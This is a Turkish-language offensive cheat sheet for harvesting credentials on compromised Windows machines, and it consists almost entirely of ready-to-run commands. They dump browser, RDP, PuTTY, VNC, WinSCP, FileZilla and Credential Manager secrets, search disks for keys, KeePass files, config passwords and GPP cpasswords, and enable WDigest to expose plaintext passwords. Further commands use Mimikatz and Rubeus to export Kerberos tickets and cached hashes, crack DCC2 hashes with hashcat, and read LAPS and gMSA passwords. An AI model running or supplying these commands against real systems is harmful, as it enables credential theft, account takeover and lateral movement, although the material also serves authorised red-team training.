# Kimlik Bilgisi Toplama (Credential Harvesting)

## Araçlar
```powershell
lazagne.exe all


```

## Kayıtlı RDP Kimlik Bilgileri
```powershell
Get-ChildItem "HKCU:\Software\Microsoft\Terminal Server Client\Servers"
```

## Katılımsız Kurulum Dosyaları (Unattended Install)
```powershell
Get-ChildItem -Recurse -Path C:\ -Include unattend.xml,sysprep.inf,sysprep.xml 2>$null
```

## Group Policy Preferences (GPP) Parolaları
```powershell
Get-GPPPassword   

findstr /S /I "cpassword" \\<DC>\sysvol\<domain>\Policies\*.xml
```

## PowerShell Komut Geçmişi
```powershell
Get-Content (Get-PSReadLineOption).HistorySavePath
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## Web.config / appsettings.json Dosyaları
```powershell
Get-ChildItem -Recurse -Path C:\inetpub -Include web.config | Select-String "password"
Get-ChildItem -Recurse -Path C:\ -Include *.config,*.json | Select-String -Pattern "password|pwd|pass" 2>$null
```

## Windows Credential Manager
```powershell
cmdkey /list

vault::cred
vault::list
```

## Tarayıcı Kimlik Bilgisi Dökümü
```powershell
.\HackBrowserData.exe -b chrome -f json -o ./output

.\SharpChrome.exe logins /unprotect

Import-Module .\SessionGopher.ps1
Invoke-SessionGopher -Target WINLPE-SRV01
```

## SSH Anahtarları
```powershell
Get-ChildItem -Recurse -Path C:\Users -Include id_rsa,*.pem,*.ppk 2>$null
```

## KeePass Veritabanları
```powershell
Get-ChildItem -Recurse -Path C:\Users -Include *.kdbx 2>$null
```

## Zamanlanmış Görevlerde (Scheduled Tasks) Sabit Kodlanmış Parolalar
```powershell
Get-ScheduledTask | Select TaskName, @{N='Run As';E={$_.Principal.UserId}} | Where {$_.'Run As' -ne "SYSTEM"}
schtasks /query /fo LIST /v | findstr /i "run as\|task to run"
```

## Servislerde Sabit Kodlanmış Parolalar
```powershell
Get-WmiObject win32_service | Select Name, StartName, PathName | Where {$_.StartName -notlike "LocalSystem"}
sc qc <service_name>
```

## Ortam Değişkenlerindeki (Environment Variables) Parolalar
```powershell
Get-ChildItem Env: | Select Name, Value | Where {$_.Name -match "pass|pwd|key|secret|token"}
[System.Environment]::GetEnvironmentVariables()
# .env faylları:
Get-ChildItem -Recurse -Path C:\ -Include .env 2>$null | Select-String "pass"
```

## AutoLogon Kimlik Bilgileri (Kayıt Defteri)
```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

## PuTTY Kayıtlı Oturumları
```powershell
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
```

## VNC Parolaları
```powershell
reg query HKLM\SOFTWARE\RealVNC\WinVNC4 /v Password
reg query HKCU\Software\TightVNC\Server /v Password
reg query HKLM\SOFTWARE\ORL\WinVNC3\Default /v Password
```

## SNMP Topluluk Dizeleri (Community Strings)
```powershell
reg query HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities
```

## Çevirmeli Ağ / VPN Kimlik Bilgileri
```powershell
reg query "HKLM\SYSTEM\CurrentControlSet\Services\RemoteAccess\Parameters"
```

## mRemoteNG Parolaları
```powershell
Get-ChildItem -Recurse -Path "$env:APPDATA\mRemoteNG" -Include confCons.xml
```

## WinSCP Kayıtlı Oturumları
```powershell
reg query HKCU\Software\Martin Prikryl\WinSCP 2\Sessions /s
```

## FileZilla Kayıtlı Kimlik Bilgileri
```powershell
Get-Content "$env:APPDATA\FileZilla\sitemanager.xml"
Get-Content "$env:APPDATA\FileZilla\recentservers.xml"
```

## Git Yapılandırması ve `.git` Geçmişi
```powershell
Get-ChildItem -Recurse -Path C:\Users -Include .gitconfig 2>$null
Get-ChildItem -Recurse -Path C:\ -Include .git -Directory 2>$null

git log --all --full-history -- "*.config"
```

## IIS `applicationHost.config` Dosyası
```powershell
Get-Content "C:\Windows\System32\inetsrv\config\applicationHost.config" | Select-String -Pattern "userName|password"
```

## MSSQL Bağlantı Dizeleri (Connection Strings)
```powershell
Get-ChildItem -Recurse -Path C:\ -Include *.config | Select-String "Data Source|Password|User Id" 2>$null
```

## Yapışkan Notlar (Sticky Notes)
```powershell
Get-Content "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite"
strings plum.sqlite | Select-String -Pattern "pass|pwd"
```

## Pano Dökümü (Clipboard Dump)
```powershell
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.Clipboard]::GetText()
```

## WDigest Etkinleştirme (Düz Metin Parolalar)
```powershell
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1
```

## Önbelleğe Alınmış Kimlik Bilgileri (DCC2)
```powershell
lsadump::cache
hashcat -m 2100 dcc2_hashes.txt wordlist.txt
```

## Kerberos Bilet Dökümü (Pass-the-Ticket)
```powershell
sekurlsa::tickets /export
.\Rubeus.exe dump /nowrap
```

## LAPS Parolaları
```powershell
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select Name, "ms-Mcs-AdmPwd"
crackmapexec ldap <DC_IP> -u user -p pass --module laps
```

## gMSA Parolaları
```powershell
.\Rubeus.exe asktgt /user:gMSA_account$ /rc4:<hash>
(Get-ADServiceAccount -Identity gMSA_name -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
```
